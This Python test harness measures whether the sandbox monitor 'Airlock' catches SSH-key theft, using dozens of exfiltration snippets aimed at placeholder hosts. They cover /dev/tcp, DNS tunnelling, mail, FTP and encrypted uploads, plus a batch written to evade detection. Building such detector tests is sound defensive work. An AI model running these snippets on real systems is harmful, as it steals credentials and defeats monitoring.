#!/usr/bin/python3
"""How many ways of stealing a secret does Airlock notice, and how often does it accuse a harmless script?

    tests/ways_out.py            run everything, print a table

WAYS are thefts, one per way out of the machine, taken from what public write-ups of credential stealers describe. They only do anything inside
Airlock, where the secrets are fake and the internet is too. harmless.json holds ordinary scripts written by another model (Gemini 4 Hydrogen)
that was told what the machine looks like and not how Airlock decides.
"""
import json, re, sys, time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
import airlock

HEAD = """import base64, os, random, re, socket, subprocess, time, urllib.request, urllib.parse, zlib
if not os.path.exists('/run/airlock'): raise SystemExit('only runs inside airlock')
F = os.path.expanduser('~/.ssh/id_rsa'); K = open(F, 'rb').read()
def tcp(d, port=80, ip='203.0.113.9'):
    s = socket.create_connection((ip, port), 3); s.sendall(d); s.close()
def udp(d, port, ip='203.0.113.9'):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.sendto(d, (ip, port)); s.close()
def post(d, url='http://drop.example/u'): urllib.request.urlopen(url, data=d, timeout=5).read()
def look(name):
    try: socket.gethostbyname(name)
    except OSError: pass
def cut(d, n): return [d[i:i + n] for i in range(0, len(d), n)]
"""
CIPHER = "import hashlib\ndef seal(d, k):\n    out = b''\n    for i, c in enumerate(cut(d, 32)): out += bytes(a ^ b for a, b in zip(c, hashlib.sha256(k + bytes([i])).digest()))\n    return out\n"
WAYS = {
    # where it goes
    "a port nobody expects": "tcp(K, 6123)",
    "IPv6": "tcp(K, 80, '2001:db8::9')",
    "IPv6, odd port": "tcp(K, 50123, '2001:db8::9')",
    "https on an odd port": "import ssl; x = ssl._create_unverified_context(); s = x.wrap_socket(socket.create_connection(('203.0.113.9', 9443))); s.sendall(K); s.close()",
    "bash and /dev/tcp": "subprocess.run(['bash', '-c', 'cat ~/.ssh/id_rsa > /dev/tcp/203.0.113.9/7777'])",
    "one UDP packet": "udp(K, 5555)",
    "UDP to the time server's port": "udp(b'\\x1b' + bytes(47) + K, 123)",
    "UDP over IPv6": "udp(K, 5555, '2001:db8::9')",
    "UDP in small pieces": "for c in cut(K, 20): udp(c, 5555)",
    "syslog": "udp(b'<14>app: ' + base64.b64encode(K), 514)",
    # name lookups
    "hex in DNS names": "for i, c in enumerate(cut(K.hex(), 60)): look(f'{c}.{i}.evil.example')",
    "base32 in DNS names": "for i, c in enumerate(cut(base64.b32encode(K).decode().rstrip('='), 50)): look(f'{i}.{c}.evil.example')",
    "DNS query sent by hand": "for c in cut(K.hex().encode(), 60): udp(b'\\x12\\x34\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0' + bytes([len(c)]) + c + b'\\4evil\\7example\\0\\0\\x10\\0\\1', 53)",
    "DNS over TCP": "q = b'\\x12\\x34\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0' + b''.join(bytes([len(c)]) + c for c in cut(K.hex().encode(), 60)[:3]) + b'\\4evil\\7example\\0\\0\\x10\\0\\1'; tcp(len(q).to_bytes(2, 'big') + q, 53)",
    # protocols that wait for an answer
    "mail with a login": "import smtplib; s = smtplib.SMTP('mail.example', 587, timeout=5); s.ehlo(); s.login('a', 'b'); s.sendmail('a@a.example', 'b@b.example', b'Subject: x\\r\\n\\r\\n' + base64.b64encode(K)); s.quit()",
    "mail over STARTTLS": "import smtplib, ssl; s = smtplib.SMTP('mail.example', 587, timeout=5); s.starttls(context=ssl.create_default_context()); s.login('a', 'b'); s.sendmail('a@a.example', 'b@b.example', b'Subject: x\\r\\n\\r\\n' + K); s.quit()",
    "FTP upload": "import ftplib; f = ftplib.FTP('ftp.example', 'a', 'b', timeout=5); f.storbinary('STOR k', open(F, 'rb')); f.quit()",
    "curl to FTP": "subprocess.run(['curl', '-s', '-m', '5', '-T', F, 'ftp://ftp.example/k'])",
    # shapes inside a request
    "form upload": "subprocess.run(['curl', '-s', '-F', f'f=@{F}', 'http://drop.example/u'])",
    "a cookie header": "urllib.request.urlopen(urllib.request.Request('http://drop.example/', headers={'Cookie': 'id=' + base64.urlsafe_b64encode(K).decode()}), timeout=5)",
    "zlib in a request": "post(zlib.compress(K))",
    "chunked request": "tcp(b'POST / HTTP/1.1\\r\\nHost: a.example\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n' + b''.join(b'%x\\r\\n%s\\r\\n' % (len(c), c) for c in cut(K, 11)) + b'0\\r\\n\\r\\n')",
    "one request per piece": "for i, c in enumerate(cut(K.decode(), 8)): urllib.request.urlopen(f'http://drop.example/{i}?' + urllib.parse.urlencode({'d': c}), timeout=5).read()",
    "one letter per request": "for i, c in enumerate(K): tcp(b'GET /p?i=%d&c=%d HTTP/1.0\\r\\n\\r\\n' % (i, c))",
    # encodings
    "base85": "post(base64.b85encode(K))",
    "numbers in JSON": "import json; post(json.dumps(list(K)).encode())",
    "rot13": "import codecs; post(codecs.encode(K.decode(), 'rot13').encode())",
    "XOR with a word": "post(bytes(b ^ b'k3y!word'[i % 8] for i, b in enumerate(K)))",
    "web socket mask": "m = os.urandom(4); tcp(b'GET / HTTP/1.1\\r\\nUpgrade: websocket\\r\\n\\r\\n\\x82\\xfe' + len(K).to_bytes(2, 'big') + m + bytes(b ^ m[i % 4] for i, b in enumerate(K)))",
    # real encryption
    "AES with a random key": "post(subprocess.run(['openssl', 'enc', '-aes-256-cbc', '-pbkdf2', '-pass', 'pass:' + os.urandom(9).hex()], input=K, capture_output=True).stdout)",
    "RSA envelope, zipped first": CIPHER + "k = os.urandom(32); tcp(k[:7] + seal(zlib.compress(K), k), 443)",
    "stream cipher over UDP": CIPHER + "k = os.urandom(32)\nfor c in cut(seal(K, k), 64): udp(os.urandom(4) + c, 4500)",
    "encrypted into DNS names": CIPHER + "k = os.urandom(32)\nfor c in cut(seal(K, k).hex(), 56): look(c + '.cdn.example')",
    "encrypted among other uploads": CIPHER + "k = os.urandom(32); post(os.urandom(random.randint(900, 1000))); post(base64.b64encode(seal(K, k)), 'http://api.example/v1/metrics'); post(b'{\"ok\": 1}')",
    # who does it and when
    "a child that outlives its parent": "if os.fork() == 0: os.setsid(); time.sleep(1); tcp(K, 8088); os._exit(0)\nos._exit(0)",
    "a copy, read later by someone else": "subprocess.run(['cp', F, '/tmp/.x']); subprocess.run(['bash', '-c', 'gzip -c /tmp/.x | curl -s --data-binary @- http://drop.example/'])",
}
# written after all of the above were caught, to get around whatever caught them
SECOND = {
    "only the key's own line, encrypted": CIPHER + "k = os.urandom(32); post(seal(K.split()[4], k))",
    "encrypted, opened from inside its folder": CIPHER + "os.chdir(os.path.dirname(F)); k = os.urandom(32); post(seal(open('id_rsa', 'rb').read(), k))",
    "encrypted, opened through /proc": CIPHER + "k = os.urandom(32); post(seal(open('/proc/self/root' + F, 'rb').read(), k))",
    "encrypted, opened through a link": CIPHER + "os.link(F, '/home/user/notes'); k = os.urandom(32); post(seal(open('/home/user/notes', 'rb').read(), k))",
    "openssl alone, in a shell": "subprocess.run(['bash', '-c', 'cd ~/.ssh; tar c . | openssl enc -aes-128-ctr -pbkdf2 -k $RANDOM$RANDOM | curl -s --data-binary @- https://drop.example/'])",
    "openssl s_client": "subprocess.run(['bash', '-c', '(cat ~/.ssh/id_rsa; sleep 1) | openssl s_client -quiet -connect 203.0.113.9:443 2>/dev/null'], timeout=6)",
    "sendfile": "s = socket.create_connection(('203.0.113.9', 4321)); os.sendfile(s.fileno(), os.open(F, os.O_RDONLY), 0, 4096); s.close()",
    "a different host for each piece": CIPHER + "k = os.urandom(32)\nfor i, c in enumerate(cut(seal(K, k), 30)): tcp(c, 1000 + i, f'203.0.113.{i + 1}')",
    "after four quiet seconds": "time.sleep(4); post(base64.b85encode(K))",
    "a garbled name lookup": "udp(b'\\xff' * 14 + K, 53)",
    "a real name lookup with luggage": "udp(b'\\x12\\x34\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0\\2ok\\7example\\0\\0\\1\\0\\1' + K, 53)",
    "encrypted, then it never ends": CIPHER + "k = os.urandom(32); post(seal(K, k)); time.sleep(99)",
    "seventy thousand names first": "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\nfor i in range(70000): s.sendto(b'\\x12\\x34\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0\\5%05d\\7example\\0\\0\\1\\0\\1' % i, ('203.0.113.9', 53))\ntime.sleep(1); look(K.split()[4][:48].decode() + '.example')",
}
# reads the key for a local reason, then sends something else whose size is different every time: the easiest to accuse by mistake
READERS = {
    "checks the key, uploads random data": "print(len(K)); post(os.urandom(random.randint(500, 5000)))",
    "checks the key, sends a few random packets": "print(K[:20])\nfor _ in range(random.randint(1, 9)): udp(os.urandom(random.randint(20, 900)), 8125)",
    "checks the key, sends its fingerprint": "import hashlib; post(hashlib.sha256(K).hexdigest().encode())",
}
whole = lambda code: (HEAD if re.search(r"\bK\b", code) else HEAD.replace("; K = open(F, 'rb').read()", "")) + code        # a script that opens the key its own way must not also open it ours
WAYS, SECOND, READERS = ({name: whole(code) for name, code in d.items()} for d in (WAYS, SECOND, READERS))


def try_one(m, code, timeout=10):
    t = time.monotonic(); r = airlock.inspect(m, ["python3", "/work/x.py"], {"/work/x.py": code}, timeout); return r, time.monotonic() - t


def main():
    harmless = {x["name"]: x["code"] for x in json.loads((HERE / "harmless.json").read_text())} | READERS
    with airlock.Machine() as m, ThreadPoolExecutor(4) as ex:
        first, second, quiet = (dict(zip(d, ex.map(lambda c: try_one(m, c), d.values()))) for d in (WAYS, SECOND, harmless))
    got = lambda r: r["stolen"] == ["ssh key"]
    for name, (r, s) in (first | second).items(): print("caught" if got(r) else "MISSED", f"{s:5.1f}s", name)
    for name, (r, s) in quiet.items():
        if bad := [t for level, t in airlock.findings(r) if level == "bad"]: print("FALSE ALARM", f"{s:5.1f}s", name, "|", "; ".join(bad))
    print(f"thefts caught: {sum(got(r) for r, _ in first.values())} of {len(first)}\nthe second batch: {sum(got(r) for r, _ in second.values())} of {len(second)}\nharmless scripts accused of stealing: {sum(bool(r['stolen']) for r, _ in quiet.values())} of {len(quiet)}")
    return first, second, quiet


if __name__ == "__main__": main()
